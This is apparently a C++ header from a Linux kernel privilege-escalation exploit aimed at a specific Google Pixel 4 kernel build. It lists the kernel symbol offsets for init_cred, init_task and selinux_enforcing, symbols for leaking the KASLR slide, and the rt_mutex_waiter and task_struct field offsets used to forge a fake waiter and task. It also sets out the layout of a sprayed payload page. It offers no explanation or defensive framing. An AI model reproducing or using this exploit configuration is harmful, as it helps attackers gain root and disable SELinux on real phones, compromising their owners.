#ifndef TARGET_H
#define TARGET_H

#include "kernel/target_constants.hpp"

/* Compiled-in Google Pixel 4 (flame, SM8150) geometry for
 * 4.14.276-g6ef255005cea-ab9062920. Profile-supplied offsets still take
 * precedence through kernel/runtime_struct_offsets.h. */
namespace lsprivilege::kernel {
    inline constexpr const char *BUILD_VARIANT_LABEL = "pixel4";

    /* Kernel address layout. The Pixel 4 loads the image at physical
     * 0x88080000 with DRAM base 0x80000000, so the direct-map alias of every
     * image offset is exactly link_base + offset. */
    inline constexpr std::uintptr_t KIMAGE_TEXT_BASE = target::address::kImageTextBase;
    inline constexpr std::uintptr_t MTK_VADDR_BASE = target::address::kMtkVirtualBase;
    inline constexpr std::uintptr_t P0_PAGE_OFFSET = target::address::kPageOffset;
    inline constexpr std::uintptr_t P0_PHYS_OFFSET = target::address::kPhysicalOffset;
    inline constexpr std::uintptr_t KERNELSNITCH_IDENTITY_START =
            target::address::kKernelSnitchIdentityStart;
    inline constexpr std::uintptr_t KERNELSNITCH_IDENTITY_END =
            target::address::kKernelSnitchIdentityEnd;
    inline constexpr std::uintptr_t DIRECT_MAP_BASE = target::address::kDirectMapBase;
    inline constexpr std::uintptr_t DIRECT_MAP_END = target::address::kDirectMapEnd;
    inline constexpr std::uintptr_t VMEMMAP_START = target::address::kVmemmapStart;

    /* Device/profile defaults. */
    inline constexpr unsigned long long P0_KERNEL_PHYS_LOAD = 0x88080000ULL;
    inline constexpr unsigned long long QC_GKI_6_12_PHYS_LOAD = 0xc7800000ULL;
    inline constexpr unsigned long long XRING_KERNEL_PHYS_LOAD = 0x80200000ULL;

    /* Symbol offsets relative to _text (0xffffff8008080000). */
    inline constexpr unsigned long long INIT_TASK_OFF = 0x2a0d500ULL;
    inline constexpr unsigned long long INIT_CRED_OFF = 0x2a1e540ULL;
    inline constexpr unsigned long long ROOT_TASK_GROUP_OFF = 0x2ccced0ULL;
    inline constexpr unsigned long long SELINUX_ENFORCING_OFF = 0x2e333b9ULL;

    /* KASLR leak symbols. random_table.boot_id[].data is the pointer field at
     * random_table + 0x148; loggers[0][1] is the slot holding &nfulnl_logger
     * once nfnetlink_log_init() has registered the ULOG logger. */
    inline constexpr unsigned long long SLIDE_NFULNL_LOGGER_OFF = 0x2a03320ULL;
    inline constexpr unsigned long long SLIDE_LOGGERS_0_1_OFF = 0x2a03250ULL;
    inline constexpr unsigned long long SLIDE_RANDOM_BOOT_ID_DATA_OFF = 0x2aa9680ULL;
    inline constexpr unsigned long long SLIDE_SYSCTL_BOOTID_OFF = 0x2ea1c1cULL;

    inline constexpr unsigned long long INIT_TASK = KIMAGE_TEXT_BASE + INIT_TASK_OFF;
    inline constexpr unsigned long long INIT_CRED = KIMAGE_TEXT_BASE + INIT_CRED_OFF;
    inline constexpr unsigned long long ROOT_TASK_GROUP =
            KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF;
    inline constexpr unsigned long long SLIDE_NFULNL_LOGGER_IMAGE =
            KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF;
    inline constexpr unsigned long long SLIDE_LOGGERS_0_1_IMAGE =
            KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF;
    inline constexpr unsigned long long SLIDE_RANDOM_BOOT_ID_DATA_IMAGE =
            KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF;
    inline constexpr unsigned long long SLIDE_INIT_TASK_IMAGE =
            KIMAGE_TEXT_BASE + INIT_TASK_OFF;
    inline constexpr unsigned long long SLIDE_ROOT_TASK_GROUP_IMAGE =
            KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF;
    inline constexpr unsigned long long SLIDE_SYSCTL_BOOTID_IMAGE =
            KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF;

    inline constexpr int32_t TASK_THREAD_INFO_FLAGS_OFF = 0x00;

    /* 4.14 select(P) stack geometry: sys_select frame 0x80 vs sys_futex frame
     * 0xa0 places do_futex's rt_mutex_waiter at fdset global word 6. */
    inline constexpr int32_t SELECT_WAITER_WORD_SHIFT = 6;

    /* 4.14 struct rt_mutex_waiter (0x50 bytes). */
    inline constexpr int32_t WAITER_TREE_PC_OFF = 0x00;
    inline constexpr int32_t WAITER_TREE_RIGHT_OFF = 0x08;
    inline constexpr int32_t WAITER_TREE_LEFT_OFF = 0x10;
    inline constexpr int32_t WAITER_PI_TREE_PC_OFF = 0x18;
    inline constexpr int32_t WAITER_PI_TREE_RIGHT_OFF = 0x20;
    inline constexpr int32_t WAITER_PI_TREE_LEFT_OFF = 0x28;
    inline constexpr int32_t WAITER_TASK_OFF = 0x30;
    inline constexpr int32_t WAITER_LOCK_OFF = 0x38;
    inline constexpr int32_t WAITER_PRIO_OFF = 0x40;
    inline constexpr int32_t WAITER_DEADLINE_OFF = 0x48;

    /* 4.14 task_struct offsets used by the fake waiter task. */
    inline constexpr int32_t FAKE_TASK_USAGE_OFF = 0x60;
    inline constexpr int32_t FAKE_TASK_PRIO_OFF = 0xa0;
    inline constexpr int32_t FAKE_TASK_NORMAL_PRIO_OFF = 0xa8;
    inline constexpr int32_t FAKE_TASK_TASK_GROUP_OFF = 0x350;
    inline constexpr int32_t FAKE_TASK_PI_LOCK_OFF = 0x82c;
    inline constexpr int32_t FAKE_TASK_PI_WAITERS_OFF = 0x838;
    inline constexpr int32_t FAKE_TASK_PI_TOP_TASK_OFF = 0x848;
    inline constexpr int32_t FAKE_TASK_PI_BLOCKED_ON_OFF = 0x850;

    inline constexpr int32_t FAKE_WAITER_PRIO = 130;
    inline constexpr int32_t FAKE_LOCK_TOP_WAITER_PRIO = 100;
    inline constexpr int32_t FAKE_TASK_PRIO = 120;

    /* Payload page layout (user-buffer offsets; page address is
     * page_base - 0xe80 + offset). All slots must lie before 0x8e80. */
    inline constexpr std::size_t FOPS_OFF = 0x1000;
    inline constexpr std::size_t LOCK_OFF = 0x1350;
    inline constexpr std::size_t W0_OFF = 0x2220;
    inline constexpr std::size_t FAKE_TASK_OFF = 0x3200;

    inline constexpr std::size_t MM_STRUCT_SZ = 0x380;
    inline constexpr int32_t MM_ORDER = 3;
    inline constexpr std::size_t ORDER3_SIZE = 0x8000;
    inline constexpr std::size_t SKB_SEND_SIZE = 0x10000;
    inline constexpr std::size_t SKB_DATA_DELTA = 0xe80; /* payload_base = page_base - delta */
    inline constexpr int32_t KERNELSNITCH_COLLISIONS = 6;
    inline constexpr uint64_t ELF_FORMAT_OFF = 0x2a470c0ULL;
    inline constexpr uint64_t MM_BINFMT_OFF = 0x2d0ULL;
} // namespace lsprivilege::kernel

#endif
